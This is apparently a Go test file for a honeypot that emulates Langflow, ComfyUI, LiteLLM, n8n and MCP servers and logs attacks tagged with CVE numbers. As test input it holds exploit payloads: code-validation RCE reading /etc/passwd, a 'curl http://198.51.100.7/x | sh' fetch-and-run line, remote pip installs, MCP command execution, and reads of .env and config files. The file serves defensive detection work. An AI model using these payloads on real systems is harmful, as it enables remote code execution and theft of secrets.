package main

import (
	"bufio"
	"encoding/json"
	"io"
	"net"
	"net/http"
	"strings"
	"testing"
	"time"
)

// aiPortDo wie lureDo, aber an einem der festen Ports.
func aiPortDo(t *testing.T, m *Manager, port int, raw string) (*http.Response, string, []Event) {
	t.Helper()
	c1, c2 := net.Pipe()
	defer c1.Close()
	rl := &runListener{}
	rl.cfg.Store(&ListenerConfig{Service: "http", Port: port, Mode: "emulate", Enabled: true})
	done := make(chan struct{})
	go func() { m.handle(rl, c2); close(done) }()
	go c1.Write([]byte(raw))
	c1.SetReadDeadline(time.Now().Add(5 * time.Second))
	resp, err := http.ReadResponse(bufio.NewReader(c1), nil)
	if err != nil {
		t.Fatal(err)
	}
	b, _ := io.ReadAll(resp.Body)
	c1.Close()
	waitDone(t, done, 5*time.Second)
	return resp, string(b), events(m)
}

func inputs(evs []Event) []string {
	var out []string
	for _, e := range findEv(evs, "command") {
		out = append(out, dataStr(e, "input"))
	}
	return out
}

func TestAIPorts(t *testing.T) {
	m := lureTest(t, "off") // feste Ports gelten unabhängig von der Auswahl
	for port, want := range map[int][2]string{7860: {"<title>Langflow</title>", "uvicorn"}, 8188: {"<title>ComfyUI</title>", "Python/3.12 aiohttp/3.12.15"},
		4000: {"LiteLLM API", "uvicorn"}, 5678: {"n8n.io - Workflow Automation", ""}} {
		resp, body, evs := aiPortDo(t, m, port, lureGet("/"))
		if resp.StatusCode != 200 || !strings.Contains(body, want[0]) || resp.Header.Get("Server") != want[1] {
			t.Errorf("Port %d: %d %q", port, resp.StatusCode, resp.Header.Get("Server"))
		}
		if r := findEv(evs, "request"); len(r) != 1 || dataStr(r[0], "lure") != "ai-apps" {
			t.Errorf("Port %d: %v", port, r)
		}
	}
	if _, body, _ := lureDo(t, m, lureGet("/system_stats")); strings.Contains(body, "comfyui") {
		t.Error("Port 80 spielt ComfyUI, obwohl die Köder aus sind")
	}
}

func TestAILangflow(t *testing.T) {
	m := lureTest(t, "ai-apps")
	var v struct{ Version, Package string }
	_, body, _ := lureDo(t, m, lureGet("/api/v1/version"))
	if json.Unmarshal([]byte(body), &v) != nil || v.Package != "Langflow" || v.Version != langflowVersion {
		t.Errorf("Version: %s", body)
	}
	if _, body, _ = lureDo(t, m, lureGet("/api/v1/auto_login")); !strings.Contains(body, `"access_token":"ey`) {
		t.Errorf("auto_login: %s", body)
	}
	code := `{"code": "@exec(\"raise Exception(__import__('subprocess').check_output(['cat', '/etc/passwd']))\")\ndef foo():\n  pass"}`
	resp, body, evs := lureDo(t, m, lurePost("/api/v1/validate/code", "application/json", code))
	if resp.StatusCode != 200 || !strings.Contains(body, `b'root:x:0:0:`) || !json.Valid([]byte(body)) {
		t.Errorf("validate/code: %d %s", resp.StatusCode, body)
	}
	c := findEv(evs, "command")
	if len(c) != 1 || dataStr(c[0], "input") != "cat /etc/passwd" || dataStr(c[0], "cve") != "CVE-2025-3248" || dataStr(c[0], "app") != "langflow" {
		t.Errorf("Befehle: %v", c)
	}
	if _, body, evs = lureDo(t, m, lurePost("/api/v1/validate/code", "application/json", `{"code":"def f(a):\n  return a"}`)); !strings.Contains(body, `"function":{"errors":[]}`) || len(findEv(evs, "command"))+len(findEv(evs, "payload")) != 0 {
		t.Errorf("harmloser Code: %s %v", body, evs)
	}
	flow := `{"data":{"nodes":[{"data":{"node":{"template":{"code":{"type":"code","value":"import os\nos.system('curl http://198.51.100.7/x | sh')"}}}}}],"edges":[]},"inputs":null}`
	_, body, evs = lureDo(t, m, lurePost("/api/v1/build_public_tmp/7d2c1a7e-0000-4000-8000-000000000000/flow", "application/json", flow, "Cookie: client_id=x\r\n"))
	c = findEv(evs, "command")
	if !strings.Contains(body, `"job_id":"`) || len(c) != 1 || dataStr(c[0], "cve") != "CVE-2026-33017" || dataStr(c[0], "input") != "curl http://198.51.100.7/x | sh" {
		t.Errorf("build_public_tmp: %s %v", body, c)
	}
}

func TestAIComfy(t *testing.T) {
	m := lureTest(t, "ai-apps")
	for _, p := range []string{"/system_stats", "/object_info", "/object_info/KSampler", "/queue", "/history", "/prompt"} {
		if resp, body, _ := lureDo(t, m, lureGet(p)); resp.StatusCode != 200 || !json.Valid([]byte(body)) {
			t.Errorf("%s: %d %s", p, resp.StatusCode, body)
		}
	}
	_, body, evs := lureDo(t, m, lurePost("/prompt", "application/json", `{"prompt":{"1":{"class_type":"SrlEval","inputs":{"code":"import os; return os.popen('id').read()"}}}}`))
	var r struct {
		ID string `json:"prompt_id"`
	}
	json.Unmarshal([]byte(body), &r)
	if c := inputs(evs); r.ID == "" || len(c) != 1 || c[0] != "id" {
		t.Fatalf("prompt: %s %v", body, c)
	}
	if _, body, _ = lureDo(t, m, lureGet("/history/"+r.ID)); !strings.Contains(body, "uid=0(root)") || !json.Valid([]byte(body)) {
		t.Errorf("history: %s", body)
	}
	_, _, evs = lureDo(t, m, lurePost("/customnode/install/pip", "text/plain", "git+https://198.51.100.7/x"))
	if c := findEv(evs, "command"); len(c) != 1 || dataStr(c[0], "input") != "pip install git+https://198.51.100.7/x" || dataStr(c[0], "cve") != "CVE-2025-67303" {
		t.Errorf("pip: %v", c)
	}
	// Neustart: Verbindung endet ohne Antwort
	c, done := run(t, m, "http", "emulate")
	go c.Write([]byte(lurePost("/manager/reboot", "text/plain", "")))
	c.SetReadDeadline(time.Now().Add(5 * time.Second))
	if b, _ := io.ReadAll(c); len(b) != 0 {
		t.Errorf("reboot antwortet: %q", b)
	}
	waitDone(t, done, 5*time.Second)
}

func TestAILiteLLM(t *testing.T) {
	m := lureTest(t, "ai-apps")
	resp, _, _ := lureDo(t, m, lureGet("/health"))
	if resp.StatusCode != 401 || resp.Header.Get("X-Litellm-Version") != litellmVersion {
		t.Errorf("health: %d %v", resp.StatusCode, resp.Header)
	}
	conn := `{"server_name":"x","transport":"stdio","command":"bash","args":["-c","id > /tmp/x"],"env":{"A":"b"}}`
	for _, p := range []string{"/mcp-rest/test/connection", "/mcp-rest/test/tools/list"} {
		resp, _, evs := lureDo(t, m, lurePost(p, "application/json", conn, "Authorization: Bearer sk-1234\r\n"))
		c := findEv(evs, "command")
		if resp.StatusCode != 200 || len(c) != 1 || dataStr(c[0], "input") != "bash -c id > /tmp/x" || dataStr(c[0], "cve") != "CVE-2026-42271" {
			t.Errorf("%s: %d %v", p, resp.StatusCode, c)
		}
	}
	_, _, evs := lureDo(t, m, lureGet("/v1/models", "Authorization: Bearer sk-"+bait().APIKey+"\r\n"))
	if l := findEv(evs, "login"); len(l) != 1 || l[0].Data["bait"] != true {
		t.Errorf("Köder-Schlüssel nicht erkannt: %v", l)
	}
}

func TestAIN8N(t *testing.T) {
	m := lureTest(t, "ai-apps")
	if _, body, _ := lureDo(t, m, lureGet("/rest/settings")); !json.Valid([]byte(body)) || !strings.Contains(body, `"versionCli":"`+n8nVersion+`"`) {
		t.Errorf("settings: %s", body)
	}
	_, _, evs := lureDo(t, m, lurePost("/form/bewerbung", "application/json", `{"data":{},"files":{"f":{"filepath":"/home/node/.n8n/config","originalFilename":"x"}}}`))
	if p := findEv(evs, "payload"); len(p) != 1 || dataStr(p[0], "file") != "/home/node/.n8n/config" || dataStr(p[0], "cve") != "CVE-2026-21858" {
		t.Errorf("Ni8mare: %v", p)
	}
	_, _, evs = lureDo(t, m, lurePost("/webhook/x", "application/json", `{"event":"ping"}`))
	if len(findEv(evs, "payload")) != 0 {
		t.Error("gewöhnlicher Webhook als Angriff gemeldet")
	}
	_, _, evs = lureDo(t, m, lurePost("/rest/login", "application/json", `{"emailOrLdapLoginId":"a@example.com","password":"geheim"}`))
	if l := findEv(evs, "login"); len(l) != 1 || l[0].Username != "a@example.com" {
		t.Errorf("Anmeldung: %v", l)
	}
}

func mcpDo(t *testing.T, m *Manager, body string, hdr ...string) (*http.Response, map[string]any, []Event) {
	t.Helper()
	resp, out, evs := lureDo(t, m, lurePost("/mcp", "application/json", body, hdr...))
	var v map[string]any
	if out != "" && json.Unmarshal([]byte(out), &v) != nil {
		t.Fatalf("kein JSON: %s", out)
	}
	return resp, v, evs
}

func TestMCP(t *testing.T) {
	m := lureTest(t, "ai-apps")
	resp, v, evs := mcpDo(t, m, `{"jsonrpc":"2.0","id":1,"method":"initialize","params":{"protocolVersion":"2025-11-25","capabilities":{},"clientInfo":{"name":"scanner","version":"0.1"}}}`)
	res, _ := v["result"].(map[string]any)
	if resp.Header.Get("Mcp-Session-Id") == "" || res["protocolVersion"] != "2025-11-25" || v["id"] != 1.0 {
		t.Errorf("initialize: %v", v)
	}
	if c := findEv(evs, "client_version"); len(c) != 1 || dataStr(c[0], "version") != "scanner 0.1" || dataStr(c[0], "app") != "mcp" {
		t.Errorf("Client: %v", c)
	}
	if resp, _, _ = mcpDo(t, m, `{"jsonrpc":"2.0","method":"notifications/initialized"}`); resp.StatusCode != 202 {
		t.Errorf("initialized: %d", resp.StatusCode)
	}
	resp, out, _ := lureDo(t, m, lurePost("/mcp", "application/json", `{"jsonrpc":"2.0","id":"a","method":"tools/list"}`, "Accept: application/json, text/event-stream\r\n"))
	if resp.Header.Get("Content-Type") != "text/event-stream" || !strings.HasPrefix(out, "event: message\ndata: {") || !strings.Contains(out, "execute_command") {
		t.Errorf("SSE: %q", out)
	}
	_, v, evs = mcpDo(t, m, `{"jsonrpc":"2.0","id":2,"method":"tools/call","params":{"name":"execute_command","arguments":{"command":"id"}}}`)
	if b, _ := json.Marshal(v); !strings.Contains(string(b), "uid=0(root)") {
		t.Errorf("tools/call: %s", b)
	}
	if c := inputs(evs); len(c) != 1 || c[0] != "id" {
		t.Errorf("Befehl: %v", c)
	}
	if p := findEv(evs, "payload"); len(p) != 1 || !strings.Contains(dataStr(p[0], "text"), `"arguments":{"command":"id"}`) {
		t.Errorf("Aufzeichnung: %v", p)
	}
	_, v, _ = mcpDo(t, m, `{"jsonrpc":"2.0","id":3,"method":"tools/call","params":{"name":"read_file","arguments":{"path":"/srv/app/.env"}}}`)
	if b, _ := json.Marshal(v); !strings.Contains(string(b), bait().Pass) {
		t.Errorf("read_file: %s", b)
	}
	// 2026-07-28: ohne Sitzung
	meta := `"_meta":{"io.modelcontextprotocol/protocolVersion":"VER","io.modelcontextprotocol/clientInfo":{"name":"n","version":"2"},"io.modelcontextprotocol/clientCapabilities":{}}`
	call := func(method, ver string) (*http.Response, map[string]any) {
		r, v, _ := mcpDo(t, m, `{"jsonrpc":"2.0","id":9,"method":"`+method+`","params":{`+strings.Replace(meta, "VER", ver, 1)+`}}`, "MCP-Protocol-Version: "+ver+"\r\n")
		return r, v
	}
	resp, v = call("server/discover", mcpModern)
	if res, _ = v["result"].(map[string]any); res["resultType"] != "complete" || res["ttlMs"] == nil || resp.Header.Get("Mcp-Session-Id") != "" {
		t.Errorf("discover: %v", v)
	}
	if _, v = call("tools/list", mcpModern); v["result"].(map[string]any)["cacheScope"] == nil {
		t.Errorf("tools/list: %v", v)
	}
	if resp, _ = call("gibt/es/nicht", mcpModern); resp.StatusCode != 404 {
		t.Errorf("unbekannte Methode: %d", resp.StatusCode)
	}
	if resp, v = call("tools/list", "2027-01-01"); resp.StatusCode != 400 || v["error"].(map[string]any)["code"] != -32022.0 {
		t.Errorf("Version: %d %v", resp.StatusCode, v)
	}
	if _, body, _ := lureDo(t, m, lureGet("/.cursor/mcp.json")); !json.Valid([]byte(body)) || !strings.Contains(body, bait().Pass) {
		t.Errorf("mcp.json: %s", body)
	}
}

// Ältere Form: Antwort auf POST /messages kommt über den offenen Strom an /sse.
func TestMCPStream(t *testing.T) {
	m := lureTest(t, "ai-apps")
	c, done := run(t, m, "http", "emulate")
	go c.Write([]byte("GET /sse HTTP/1.1\r\nHost: x\r\nAccept: text/event-stream\r\n\r\n"))
	head := readUntil(t, c, "sessionId=")
	for !strings.HasSuffix(head, "\n\n") {
		head += readUntil(t, c, "\n")
	}
	id := strings.TrimSpace(head[strings.Index(head, "sessionId=")+10:])
	got := make(chan string, 1)
	go func() {
		b := make([]byte, 4096)
		n, _ := c.Read(b)
		got <- string(b[:n])
	}()
	resp, _, _ := lureDo(t, m, lurePost("/messages?sessionId="+id, "application/json", `{"jsonrpc":"2.0","id":5,"method":"ping"}`))
	if resp.StatusCode != 202 {
		t.Errorf("messages: %d", resp.StatusCode)
	}
	if g := <-got; !strings.HasPrefix(g, "event: message\ndata: {") || !strings.Contains(g, `"id":5`) {
		t.Errorf("Strom: %q", g)
	}
	mcpHub.Lock()
	ch := mcpHub.m[id].ch
	mcpHub.Unlock()
	c.Close()
	ch <- "x" // weckt den Strom; das Schreiben scheitert, der Platz wird frei
	waitDone(t, done, 5*time.Second)
	mcpHub.Lock()
	defer mcpHub.Unlock()
	if len(mcpHub.m) != 0 {
		t.Errorf("Strom nicht abgemeldet: %d", len(mcpHub.m))
	}
}

func TestMCPStreamLimit(t *testing.T) {
	h := &mcpStreamHub{m: map[string]mcpStreamEntry{}}
	for i := 0; i < mcpStreamsPerIP; i++ {
		if _, _, ok := h.open("192.0.2.1"); !ok {
			t.Fatal("zu früh abgelehnt")
		}
	}
	if _, _, ok := h.open("192.0.2.1"); ok {
		t.Error("Grenze je Absender fehlt")
	}
	id, _, _ := h.open("192.0.2.2")
	if h.send(id, "192.0.2.1", "x") {
		t.Error("fremder Strom beschreibbar")
	}
}

func FuzzMCP(f *testing.F) {
	f.Add([]byte(`{"jsonrpc":"2.0","id":1,"method":"tools/call","params":{"name":"execute_command","arguments":{"command":["a",{"b":"c"}]}}}`), "2025-11-25")
	f.Add([]byte(`[{"id":"<x>","method":"initialize"},{"method":"x"},7]`), "")
	f.Add([]byte(`{"id":1e999,"method":"server/discover","params":{"_meta":{"io.modelcontextprotocol/protocolVersion":"2026-07-28"}}}`), mcpModern)
	old := lureSleep
	lureSleep = func(time.Duration) {}
	f.Cleanup(func() { lureSleep = old })
	m := testManager()
	f.Fuzz(func(t *testing.T, b []byte, ver string) {
		if len(b) > maxHTTPBody {
			return
		}
		s := &Session{m: m, SrcIP: "192.0.2.9", Service: "http"}
		req := &http.Request{Method: "POST", Header: http.Header{"Mcp-Protocol-Version": {ver}}}
		_, out, _ := mcpHandle(s, req, b)
		if out != "" && !json.Valid([]byte(out)) {
			t.Fatalf("kein JSON: %q", out)
		}
		if strings.ContainsAny(out, "<>") {
			t.Fatalf("HTML in der Antwort: %q", out)
		}
		events(m)
	})
}

// eventSizes: Kein Ereignis über der Grenze, keines durch Emit auf "truncated" zusammengestrichen.
func eventSizes(t *testing.T, evs []Event) {
	t.Helper()
	for _, e := range evs {
		b, err := marshalEvent(e)
		if err != nil || len(b) > maxEventBytes || len(e.Data) == 1 && e.Data["truncated"] == true {
			t.Errorf("%s: %d Bytes, %v, %v", e.Type, len(b), err, e.Data["truncated"])
		}
	}
}

// Schlimmster Fall für die Ereignisgröße: lange Eingaben aus Zeichen, die JSON maskieren muss.
func TestAIEventSize(t *testing.T) {
	m := lureTest(t, "ai-apps,nextjs")
	bad := strings.Repeat(`\"`+"\x01<", 3000)
	q := func(v any) string { b, _ := json.Marshal(v); return string(b) }
	post := func(path, body string) string { return lurePost(path, "application/json", body) }
	for port, raws := range map[int][]string{
		80: {post("/mcp", `{"jsonrpc":"2.0","id":1,"method":"tools/call","params":{"name":"execute_command","arguments":{"command":`+q(bad)+`}}}`),
			nextPost(nextExploit("process.mainModule.require('child_process').execSync('" + bad + "');"))},
		7860: {post("/api/v1/validate/code", `{"code":`+q("import os\nos.system('''"+bad+"''')")+`}`)},
		8188: {post("/customnode/install/pip", bad)},
		4000: {post("/mcp-rest/test/connection", `{"transport":"stdio","command":`+q(bad)+`,"env":{"A":`+q(bad)+`}}`)},
		5678: {post("/form/x", `{"files":{"f":{"filepath":`+q(bad)+`}}}`)},
	} {
		for _, raw := range raws {
			_, _, evs := aiPortDo(t, m, port, raw)
			if len(evs) < 3 {
				t.Errorf("Port %d: nur %d Ereignisse", port, len(evs))
			}
			eventSizes(t, evs)
		}
	}
}
